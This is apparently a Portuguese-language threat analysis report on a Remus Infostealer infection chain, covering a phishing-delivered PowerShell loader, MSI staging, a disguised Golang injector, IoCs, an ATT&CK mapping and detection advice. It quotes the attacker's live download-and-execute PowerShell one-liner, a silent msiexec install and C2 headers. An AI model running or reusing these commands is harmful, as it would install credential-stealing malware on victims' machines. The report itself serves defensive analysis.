# Threat Analysis Report: Remus Infostealer Infection Chain

## 1. Resumo Executivo
Análise técnica de uma cadeia de infecção em múltiplos estágios projetada para entregar o malware **Remus Infostealer**. O ataque inicia-se via PowerShell, utilizando ofuscação e cabeçalhos HTTP customizados para evasão de análise, realiza o download de um artefato `.msi` e emprega a técnica de Masquerading entregando um binário empacotado em Golang (`MicrosoftEdge.exe`), que atua como Injetor para o payload final.

O objetivo primário desta família de malware é a exfiltração de credenciais salvas em navegadores, cookies de sessão e carteiras de criptomoedas, representando um risco crítico para indivíduos e ambientes corporativos.

## 2. Cadeia de Infecção

### Fase 1: Acesso Inicial e Loader Inicial
O ataque se inicia através de um comando PowerShell, neste caso específico foi através de phishing em uma vaga de emprego, onde o ator malicioso convencia a pessoa a colar o código original no powershell. 
Utilizando `Invoke-RestMethod` (`irm`) e `Invoke-Expression` (`iex`) para baixar e executar scripts na memória.

* **Comando Inicial:** `powershell -c "iex(irm 'fafaplaplapla.com/njwpCnrx1SbWmJtw' -UseBasicParsing"`
* **Execução em Cadeia:** O primeiro estágio aciona um segundo script (`https://fafaplaplapla.com/tZxkX4suuafbNRVd`) utilizando a flag de evasão `-ExecutionPolicy Bypass`.

![Fase1](img/fase1.png)

### Fase 2: Staging e Evasão
O script prepara o ambiente para o download do primeiro artefato (`package.msi`). A infraestrutura exige um header específico, um indício de integração com um painel de C2.
Além do header, comum em infras de C2, o ip que o payload `MicrosoftEdge.exe` conectará, aponta para um infraestrutura que distribui muitos outros payloads, indicando um possível *Malware-as-a-Service* (MaaS). Mais informações no [virustotal](https://www.virustotal.com/gui/ip-address/188.114.97.0/community).

* **Mecanismo de Download:** Requisição HTTP com o header `X-Panel-Internal: 1`.
* **User-Agent Falsificado:** Falsifica um navegador Chrome padrão para camuflar o uso do PowerShell.
* **Redundância de Infraestrutura:** Utiliza um bucket do Cloudflare R2 como C2 primário e um IP de origem como fallback.

![Fase2](img/fase2.png)

### Fase 3: Execução e Telemetria (Callback)
O script instala o artefato de forma silenciosa e envia dados telemétricos confirmando a execução para a infraestrutura do atacante.

* **Execução Silenciosa (Living off the Land):** O arquivo MSI é executado através do binário legítimo do Windows:
  `msiexec.exe /i package.msi /qn /norestart`
* **Callback de Sucesso:** Após a execução, é feita uma requisição com o cabeçalho `X-Panel-Callback: 1`.
* **Check-in no Painel C2:** Em seguida, um `POST` é enviado para `https://stayoveredinforest.top/panel/pb-fire`, sinalizando a nova infecção (Heartbeat).

![Fase3](img/fase3.png)

### Fase 4: Payload e Masquerading
A extração do `package.msi` revela um executável nomeado `MicrosoftEdge.exe`, utilizando *Masquerading* para se esconder entre os processos comuns do usuário.

* **Compilação e Ofuscação:** Binário compilado em Golang (`go1.21`), com dados comprimidos/empacotados.
![Detect it Easy](img/PE.png)

* **Indícios de Process Injection:** A extração de strings revela mapeamento dinâmico de APIs essenciais para injeção de processos:
  * `VirtualAlloc`
  * `LoadLibraryExW`
  * `GetProcAddress`
  * `syscall.loadlibrary`

![Strings](img/strings.png)

* **Buscas por domínios/ips através de regex não resultou em nada exposto nas strings.**

### Fase 5: Análise Dinâmica e Identificação
A detonação interativa isolada confirmou a extração e a comunicação com a infraestrutura principal focada na exfiltração de dados.

![Extract edge](img/msi_to_edge.png)

* **Classificação de Ameaça:** Regras Suricata identificaram o comportamento de rede como **REMUS Infostealer**.

![Remus detect](img/remus_detected.png)

* **Comunicação Final (C2):** Conexão estabelecida via proxy para o domínio `strmer.top`

![Post to proxy](img/post_to_proxy.png)


![Network log](img/network_confirmed.png)


---

## 3. IoCs

### Hashes (SHA-256)
| Arquivo | Hash | Descrição |
|---|---|---|
| `package.msi` | `5d9ed51e8c68d43b9c2f8f6c9d18eef8f808a6f872115765a4cd2b43660cad8f` | MSI Installer / Packer |
| `MicrosoftEdge.exe`| `2ec31f7f0ed881a6f33f44be53ddc89fff6f5f80390504093ddb4edccb46a830` |  Remus Info stealer |

### Network Infrastructure (Domains, IPs & URLs)

**Estágio 1 & 2:**
* `http://fafaplaplapla[.]com/njwpCnrx1SbWmJtw`
* `https://fafaplaplapla[.]com/tZxkX4suuafbNRVd`
* `https://fafaplaplapla[.]com/msi-s2/kxunkw4z-u2qv2kxd-qd76zt3x-kmcbgxy3/package.msi/f90f8ce7ace21e93c5d0a3a6fdab9aef`
* `https://pub-5eee967508114192a40c0ca052a3bb9d.r2[.]dev/package.msi`
* `http://89.34.90[.]130/kxunkw4z-u2qv2kxd-qd76zt3x-kmcbgxy3/package.msi`
* IP Associado: `89.34.90.130`

**Estágio 3 (Telemetria e Painel C2 Primário):**
* `https://fafaplaplapla[.]com/dl-callback/kxunkw4z-u2qv2kxd-qd76zt3x-kmcbgxy3/package.msi/f90f8ce7ace21e93c5d0a3a6fdab9aef`
* `https://stayoveredinforest[.]top/panel/pb-fire`
* IPs Associados: `104.21.34.29`, `172.67.167.214`, `188.114.97.0`, `188.114.96.0`, `2a06:98c1:3120::0`, `2a06:98c1:3121::0`

**Estágio 4 (Exfiltração Remus Infostealer):**
* Domínio C2: `strmer[.]top`
* IP Associado: `217.76.50.71`

**Headers:**
* `X-Panel-Internal: 1`
* `X-Panel-Callback: 1`
* `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36`


---

## 4. Mapeamento MITRE ATT&CK

O comportamento observado nesta campanha foi mapeado utilizando o framework MITRE ATT&CK para auxiliar na criação de regras de detecção.

| Tática (Tactic) | Técnica (Technique) | ID | Descrição Observada na Campanha |
| :--- | :--- | :--- | :--- |
|**Initial Access** | Phishing | `T1566` | Uso de engenharia social temática para induzir a vítima a copiar e colar o payload inicial diretamente no terminal. |
| **Execution** | Command and Scripting Interpreter: PowerShell | `T1059.001` | Uso de `iex` e `irm` para baixar e executar scripts diretamente na memória (Fileless). |
| **Execution** | System Binary Proxy Execution: Msiexec | `T1218.007` | Utilização do utilitário nativo `msiexec.exe` com parâmetros `/i`, `/qn` e `/norestart` para instalação silenciosa do artefato malicioso. |
| **Defense Evasion** | Masquerading: Match Legitimate Name | `T1036.005` | O injetor compilado em Golang é deliberadamente nomeado como `MicrosoftEdge.exe` para se camuflar na árvore de processos. |
| **Defense Evasion** | Obfuscated Files or Information: Software Packing | `T1027.002` | O binário principal apresenta alta entropia e empacotamento para dificultar a engenharia reversa estática e quebrar assinaturas de AV. |
| **Defense Evasion** | Process Injection | `T1055` | Presença das APIs `VirtualAlloc`, `LoadLibraryExW` e `GetProcAddress`, compondo a tríade clássica para injeção do payload na memória de um processo legítimo. |
| **Command and Control** | Web Service | `T1102` | Abuso de serviços de nuvem legítimos (Cloudflare R2 Bucket) para hospedagem de artefatos maliciosos (Fase 2). |
| **Command and Control** | Application Layer Protocol: Web Protocols | `T1071.001` | Comunicação telemétrica e exfiltração conduzidas via HTTP/HTTPS, utilizando cabeçalhos HTTP customizados (`X-Panel-Internal`, `X-Panel-Callback`) para validação no painel de comando. |

---
## 5. Recomendações de Defesa e Threat Hunting

Para mitigar a ameaça e detectar comportamentos semelhantes em estágios iniciais, recomenda-se a implementação dos seguintes controles e regras de monitoramento:

### Mitigação de Rede
* **Bloqueio de IoCs:** Inserir os IPs e domínios C2 listados na Seção 3 nas *blocklists* de Firewalls, Proxies Web e soluções de proteção DNS.
* **Inspeção TLS:** Garantir que o tráfego HTTPS esteja sendo inspecionado no perímetro para permitir a identificação de cabeçalhos HTTP anômalos em requisições de saída, especificamente `X-Panel-Internal` e `X-Panel-Callback`.

### Monitoramento de Endpoint

* **PowerShell com User-Agent Falsificado:** Criar alertas para invocações de rede no PowerShell (`Invoke-RestMethod`, `Invoke-WebRequest`) que incluam o parâmetro `-Headers` tentando falsificar o *User-Agent* para strings de navegadores legítimos (ex: Chrome/Edge).

* **Anomalias no Msiexec:** Monitorar a execução do processo `msiexec.exe` quando este recebe parâmetros de instalação silenciosa (`/i`, `/qn`) e o arquivo alvo está localizado em pastas temporárias do usuário (`%TEMP%`, `%AppData%`), se você utiliza qualquer serviço de alerta baseado em regras, é provável que você já seja capaz de rastrear. Aqui estão alguns exemplos de regras sigma relacionadas aos TTPs caso precise construir uma para o seu ambiente:

* [quiet install](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_msiexec_install_quiet.yml)

* [remote install](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_msiexec_install_remote.yml)
* [masquerading](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_msiexec_masquerading.yml)
* [web install](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_msiexec_web_install.yml)
--- 
## 6. Referências e Anexos

* **MalwareBazaar:** [Amostra `package.msi` e `MicrosoftEdge.exe`](https://bazaar.abuse.ch/sample/5d9ed51e8c68d43b9c2f8f6c9d18eef8f808a6f872115765a4cd2b43660cad8f/)

* **Anyrun Analysis:** [Anyrun](https://app.any.run/tasks/6558512b-9122-4e0c-b53d-ceb8971b8af4)
